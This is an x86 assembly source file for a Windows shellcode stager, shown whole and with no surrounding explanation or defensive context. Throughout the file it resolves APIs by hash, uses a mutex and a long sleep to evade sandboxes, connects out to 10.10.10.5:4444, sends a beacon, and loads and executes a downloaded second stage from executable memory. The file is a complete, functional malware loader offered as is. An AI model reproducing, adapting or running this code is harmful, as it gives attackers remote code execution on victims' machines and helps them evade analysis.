; reverse_connect: hash-resolves LoadLibraryA/GetProcAddress, then by name: single-instance mutex, long
; sleep (sandbox-timeout evasion), LoadLibrary/GetProcAddress for winsock,
; connects to 10.10.10.5:4444, sends a beacon, receives a length-prefixed
; stage 2 into RWX memory and calls it.
bits 32
%define LoadLibraryA   [ebp-0x04]
%define GetProcAddress [ebp-0x08]
%define WSAStartup     [ebp-0x10]
%define WSASocketA     [ebp-0x14]
%define connect_       [ebp-0x18]
%define send_          [ebp-0x1C]
%define recv_          [ebp-0x20]
%define CreateMutexA   [ebp-0x30]
%define Sleep          [ebp-0x34]
%define ExitProcess    [ebp-0x38]
%define VirtualAlloc   [ebp-0x3C]
%define stage_len      [ebp-0x40]

%macro RESOLVE 2
    push %2
    call find_api
    mov %1, eax
%endmacro

%macro GPA 3                    ; dest, module-reg, "name"
    call %%after
    db %3, 0
%%after:
    push %2
    call GetProcAddress
    mov %1, eax
%endmacro

start:
    cld
    mov ebp, esp
    sub esp, 0x200
    RESOLVE LoadLibraryA, HASH_LOADLIBRARYA
    RESOLVE GetProcAddress, HASH_GETPROCADDRESS
    call .k32
    db "kernel32.dll", 0
.k32:
    call LoadLibraryA
    mov ebx, eax
    GPA CreateMutexA, ebx, "CreateMutexA"
    GPA Sleep, ebx, "Sleep"
    GPA ExitProcess, ebx, "ExitProcess"
    GPA VirtualAlloc, ebx, "VirtualAlloc"

    call .mtx
    db "Global\stx_beacon_01", 0
.mtx:
    push 0
    push 0
    call CreateMutexA

    push 90000
    call Sleep

    call .ws2
    db "ws2_32", 0
.ws2:
    call LoadLibraryA
    mov ebx, eax
    GPA WSAStartup, ebx, "WSAStartup"
    GPA WSASocketA, ebx, "WSASocketA"
    GPA connect_, ebx, "connect"
    GPA send_, ebx, "send"
    GPA recv_, ebx, "recv"

    lea eax, [ebp-0x1F0]
    push eax
    push 0x0202
    call WSAStartup

    xor eax, eax
    push eax
    push eax
    push eax
    push 6                      ; IPPROTO_TCP
    push 1                      ; SOCK_STREAM
    push 2                      ; AF_INET
    call WSASocketA
    mov edi, eax

    push 0x050A0A0A             ; 10.10.10.5
    push 0x5C110002             ; AF_INET, port 4444 (big-endian)
    mov esi, esp
    push 16
    push esi
    push edi
    call connect_
    test eax, eax
    jnz .exit

    call .beacon
.bdata:
    db "STX1 checkin host=", 0x22, "desktop", 0x22, 0x0d, 0x0a
.beacon:
    pop esi
    push 0
    push .beacon - .bdata
    push esi
    push edi
    call send_

    push 0
    push 4
    lea eax, stage_len
    push eax
    push edi
    call recv_
    cmp eax, 4
    jne .exit

    push 0x40                   ; PAGE_EXECUTE_READWRITE
    push 0x3000                 ; MEM_COMMIT | MEM_RESERVE
    push dword stage_len
    push 0
    call VirtualAlloc
    mov esi, eax

    push 0
    push dword stage_len
    push esi
    push edi
    call recv_
    call esi                    ; run stage 2
.exit:
    push 0
    call ExitProcess
%include "inc/resolve.inc"
